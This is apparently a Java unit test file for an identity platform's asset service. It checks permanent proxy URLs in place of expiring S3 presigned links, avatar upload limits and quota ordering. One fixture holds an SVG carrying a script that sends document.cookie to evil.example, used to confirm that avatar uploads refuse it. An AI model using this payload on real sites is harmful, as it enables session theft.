package com.nexusiam.asset;

import com.nexusiam.asset.entity.FileAssetEntity;
import com.nexusiam.asset.mapper.FileAssetMapper;
import com.nexusiam.asset.vo.AssetVO;
import com.nexusiam.audit.AuditService;
import com.nexusiam.common.api.BizException;
import com.nexusiam.common.api.ErrorCode;
import com.nexusiam.identity.service.TenantQuotaService;
import com.nexusiam.storage.StorageProvider;
import com.nexusiam.storage.impl.LocalStorageProvider;
import com.nexusiam.storage.impl.StorageProperties;
import com.nexusiam.storage.impl.StorageService;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.mockito.ArgumentCaptor;
import org.springframework.mock.web.MockMultipartFile;

import javax.imageio.ImageIO;
import java.awt.image.BufferedImage;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyLong;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.atLeast;
import static org.mockito.Mockito.doThrow;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.times;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

/**
 * 长期保存的地址必须是永久代理路径，而非存储实现自身签发的地址（纯 Mockito，不连存储后端）。
 *
 * <p>{@code S3StorageProvider} 将 {@code StoredObject.url} 设为 7 天有效期的预签名地址
 * （{@code presignedUrl(objectKey, 7 * 24 * 3600)}）。该值存入 {@code nxi_user.avatar}
 * 或品牌 Logo 列后一周失效，并通过 OIDC {@code picture} 声明将过期地址下发给每个依赖方，
 * 界面上无差异，因为失效发生在写入之后。唯一跨 provider 永久稳定的地址是
 * {@code /api/v1/assets/raw/{objectKey}}：{@code AssetService.raw} 按该文件自身记录的
 * storageType 选择实现读取，因此切换存储类型后历史文件仍然可达。</p>
 *
 * <p>本类同时约束头像上传的两条边界：不生成变体（变体对象在 {@code nxi_file_asset} 中没有行，
 * {@code raw} 查不到其 storageType，只能回落本地实现，切换到对象存储后返回 404），
 * 以及仅接受位图（SVG 是可执行脚本的文档，而它由与控制台同源、匿名可达的
 * {@code /api/v1/assets/raw} 提供）。</p>
 */
class AssetServiceRawUrlTest {

    private static final Long TENANT = 7L;
    private static final String OBJECT_KEY = "tenant-7/avatar/2026/09/a1b2c3.png";
    /** S3StorageProvider 实际签发的形态：带签名与 7 天有效期，会过期。 */
    private static final String PRESIGNED = "https://nexusiam.s3.us-east-1.amazonaws.com/" + OBJECT_KEY
            + "?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Expires=604800&X-Amz-Signature=0f3c1a";

    private static final byte[] SVG = ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            + "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"64\" height=\"64\">"
            + "<script>document.location='https://evil.example/?c='+document.cookie</script>"
            + "<rect width=\"64\" height=\"64\"/></svg>").getBytes(StandardCharsets.UTF_8);

    private FileAssetMapper assetMapper;
    private StorageService storageService;
    private StorageProperties properties;
    private TenantQuotaService quota;
    private AssetService service;

    @BeforeEach
    void setUp() {
        assetMapper = mock(FileAssetMapper.class);
        storageService = mock(StorageService.class);
        properties = new StorageProperties();
        quota = mock(TenantQuotaService.class);
        service = new AssetService(assetMapper, storageService, mock(AuditService.class),
                new LocalStorageProvider(properties), quota);
        when(storageService.store(any())).thenAnswer(invocation -> {
            StorageProvider.StoreRequest request = invocation.getArgument(0);
            return StorageProvider.StoredObject.builder()
                    .storageType("S3")
                    .bucket("nexusiam")
                    .objectKey(request.getDirectory() + "/" + request.getOriginalFilename())
                    .url(PRESIGNED)
                    .contentType(request.getContentType())
                    .size(request.getSize())
                    .checksum("0f3c1a")
                    .build();
        });
    }

    // ============================== rawUrl ==============================

    @Test
    @DisplayName("对象存储下的资产：rawUrl 是永久代理路径，且不等于 7 天有效期的 url")
    void toVoOnAnObjectStorageAssetReturnsThePermanentProxyPath() {
        AssetVO vo = service.toVo(stored("S3", OBJECT_KEY, PRESIGNED));

        assertEquals("/api/v1/assets/raw/" + OBJECT_KEY, vo.getRawUrl());
        assertNotEquals(vo.getUrl(), vo.getRawUrl(),
                "两者相等表明 rawUrl 退回了 entity.getUrl()：对象存储下该值是预签名地址，一周后失效");
        assertFalse(vo.getRawUrl().contains("?"), "代理路径不带查询串，因此没有签名也没有有效期");
        assertEquals(PRESIGNED, vo.getUrl(), "url 保持原样，文件资产页仍用其做即时预览");
    }

    @Test
    @DisplayName("本地存储下的资产：rawUrl 与 url 均为代理路径")
    void toVoOnALocalAssetReturnsTheSameProxyPath() {
        String local = "/api/v1/assets/raw/" + OBJECT_KEY;

        AssetVO vo = service.toVo(stored("LOCAL", OBJECT_KEY, local));

        assertEquals(local, vo.getRawUrl());
        assertEquals(vo.getUrl(), vo.getRawUrl(),
                "本地实现的 url 本身即代理路径，两者一致是正确结果，不表示 rawUrl 失效");
    }

    @Test
    @DisplayName("objectKey 为空时返回 null，不拼接以 null 结尾的地址")
    void blankObjectKeyYieldsNullRatherThanAUrlEndingInNull() {
        assertNull(service.rawUrl(null));
        assertNull(service.rawUrl("   "));
        assertNull(service.toVo(stored("LOCAL", null, null)).getRawUrl());
    }

    @Test
    @DisplayName("基址为绝对地址时按原值拼接，尾斜杠不得产生双斜杠")
    void absoluteLocalBaseUrlIsHonouredWithoutDoublingTheSlash() {
        properties.setLocalBaseUrl("https://iam.example.com/api/v1/assets/raw/");

        assertEquals("https://iam.example.com/api/v1/assets/raw/" + OBJECT_KEY, service.rawUrl(OBJECT_KEY));
    }

    // ============================== urlOf（品牌等资源位的读时解析） ==============================

    /*
     * 品牌主表只存 assetId，地址在每次渲染时取得，因此 urlOf 是这些图片的唯一出口：
     * 其退回 entity.getUrl() 时，表现为上传一周后 Logo、登录页背景、邮件签名档全部失效，
     * 而控制台预览无差异（预览读取的是新签发的 AssetVO.url）。
     */

    @Test
    @DisplayName("对象存储资产的 urlOf 返回代理路径：预签名地址一周后返回 403")
    void urlOfReturnsThePermanentPathRatherThanTheStoredPresignedUrl() {
        when(assetMapper.selectById(11L)).thenReturn(stored("S3", OBJECT_KEY, PRESIGNED));

        String url = service.urlOf(11L);

        assertEquals("/api/v1/assets/raw/" + OBJECT_KEY, url);
        assertFalse(url.contains("X-Amz-Signature"), "带签名串表明读回了 entity.getUrl()");
    }

    @Test
    @DisplayName("本地存储资产的 urlOf 与 url 同串：该缺陷仅在切换到对象存储后暴露")
    void urlOfOnALocalAssetKeepsReturningTheSamePath() {
        when(assetMapper.selectById(11L))
                .thenReturn(stored("LOCAL", OBJECT_KEY, "/api/v1/assets/raw/" + OBJECT_KEY));

        assertEquals("/api/v1/assets/raw/" + OBJECT_KEY, service.urlOf(11L));
    }

    @Test
    @DisplayName("未传资源位、资产已删、objectKey 为空：urlOf 一律返回 null，调用方按图片缺失渲染")
    void urlOfYieldsNullWhenThereIsNothingToServe() {
        assertNull(service.urlOf(null));
        when(assetMapper.selectById(12L)).thenReturn(null);
        assertNull(service.urlOf(12L));
        when(assetMapper.selectById(13L)).thenReturn(stored("S3", null, PRESIGNED));
        assertNull(service.urlOf(13L), "仅存过期 url 的残留行不得拼接为 /api/v1/assets/raw/null");
    }

    // ============================== 头像上传的边界 ==============================

    @Test
    @DisplayName("头像上传拒绝 SVG：其为可在同源执行脚本的文档，而 raw 端点匿名可达")
    void avatarUploadRejectsSvg() {
        MockMultipartFile file = new MockMultipartFile("file", "logo.svg", "image/svg+xml", SVG);

        BizException ex = assertThrows(BizException.class,
                () -> service.upload(TENANT, file, AssetService.PURPOSE_AVATAR, null));

        assertEquals(ErrorCode.FILE_TYPE_NOT_ALLOWED.getCode(), ex.getCode());
        assertTrue(ex.getMessage().contains("头像"), "错误消息需指明头像路径的限制，实际是: " + ex.getMessage());
        verify(storageService, never()).store(any());
        verify(assetMapper, never()).insert(any(FileAssetEntity.class));
    }

    @Test
    @DisplayName("声明为 PNG 的 SVG 在 FileTypeGuard 阶段即被拒绝，不进入头像判断")
    void avatarUploadRejectsAnSvgDisguisedAsPng() {
        MockMultipartFile file = new MockMultipartFile("file", "logo.png", "image/png", SVG);

        BizException ex = assertThrows(BizException.class,
                () -> service.upload(TENANT, file, AssetService.PURPOSE_AVATAR, null));

        assertEquals(ErrorCode.FILE_TYPE_NOT_ALLOWED.getCode(), ex.getCode());
        assertEquals("文件扩展名与真实内容不一致", ex.getMessage(),
                "必须在嗅探出真实类型后拒绝：否则声明 png 实为 svg 会绕过头像的位图判断");
        verify(storageService, never()).store(any());
    }

    @Test
    @DisplayName("品牌 Logo 路径仍接受 SVG：头像的限制未收窄 FileTypeGuard 的白名单")
    void logoUploadStillAcceptsSvg() {
        MockMultipartFile file = new MockMultipartFile("file", "logo.svg", "image/svg+xml", SVG);

        AssetVO vo = service.upload(TENANT, file, "logo", null);

        assertEquals("image/svg+xml", vo.getContentType());
        verify(assetMapper).insert(any(FileAssetEntity.class));
    }

    @Test
    @DisplayName("头像上传仅存主对象、不生成变体：变体在 nxi_file_asset 中没有行，raw 只能回落本地实现")
    void avatarUploadStoresNoVariants() throws IOException {
        MockMultipartFile file = new MockMultipartFile("file", "photo.png", "image/png", png(300, 200));

        AssetVO vo = service.upload(TENANT, file, AssetService.PURPOSE_AVATAR, null);

        verify(storageService, times(1)).store(any());
        assertEquals("[]", capturedEntity().getVariants(),
                "变体地址一律不可用：切换到对象存储后返回 404，头像需长期存入 nxi_user.avatar");
        assertEquals("/api/v1/assets/raw/tenant-7/avatar/photo.png", vo.getRawUrl());
    }

    @Test
    @DisplayName("非头像用途仍生成变体：purpose 入参未影响 Logo 的四个尺寸")
    void logoUploadStillGeneratesVariants() throws IOException {
        MockMultipartFile file = new MockMultipartFile("file", "photo.png", "image/png", png(300, 200));

        service.upload(TENANT, file, "logo", null);

        // 主对象一次，至少一个变体各一次
        verify(storageService, atLeast(2)).store(any());
        assertFalse("[]".equals(capturedEntity().getVariants()), "Logo 的变体被 purpose 入参一并关闭");
    }

    // ============================== 存储量配额 ==============================

    @Test
    @DisplayName("存储配额在写入存储之前判定，且按租户与本次字节数判定")
    void storageQuotaIsCheckedBeforeAnythingIsWritten() {
        doThrow(new BizException(ErrorCode.QUOTA_EXCEEDED, "租户存储用量已达配额上限(1.0 MB)"))
                .when(quota).checkStorageQuota(eq(TENANT), anyLong());
        MockMultipartFile file = new MockMultipartFile("file", "logo.svg", "image/svg+xml", SVG);

        BizException ex = assertThrows(BizException.class, () -> service.upload(TENANT, file, "logo", null));

        assertEquals(ErrorCode.QUOTA_EXCEEDED.getCode(), ex.getCode());
        verify(quota).checkStorageQuota(TENANT, SVG.length);
        verify(storageService, never()).store(any());
        verify(assetMapper, never()).insert(any(FileAssetEntity.class));
    }

    // ============================== 桩与断言辅助 ==============================

    private static FileAssetEntity stored(String storageType, String objectKey, String url) {
        FileAssetEntity entity = new FileAssetEntity();
        entity.setId(11L);
        entity.setTenantId(TENANT);
        entity.setAssetKey("a1b2c3.png");
        entity.setOriginalName("a1b2c3.png");
        entity.setStorageType(storageType);
        entity.setBucket("nexusiam");
        entity.setObjectKey(objectKey);
        entity.setUrl(url);
        entity.setContentType("image/png");
        entity.setSizeBytes(2048L);
        entity.setChecksum("0f3c1a");
        entity.setPurpose("avatar");
        entity.setPublicRead(1);
        entity.setVariants("[]");
        return entity;
    }

    private FileAssetEntity capturedEntity() {
        ArgumentCaptor<FileAssetEntity> captor = ArgumentCaptor.forClass(FileAssetEntity.class);
        verify(assetMapper).insert(captor.capture());
        return captor.getValue();
    }

    private static byte[] png(int width, int height) throws IOException {
        BufferedImage image = new BufferedImage(width, height, BufferedImage.TYPE_INT_RGB);
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        ImageIO.write(image, "png", out);
        return out.toByteArray();
    }
}
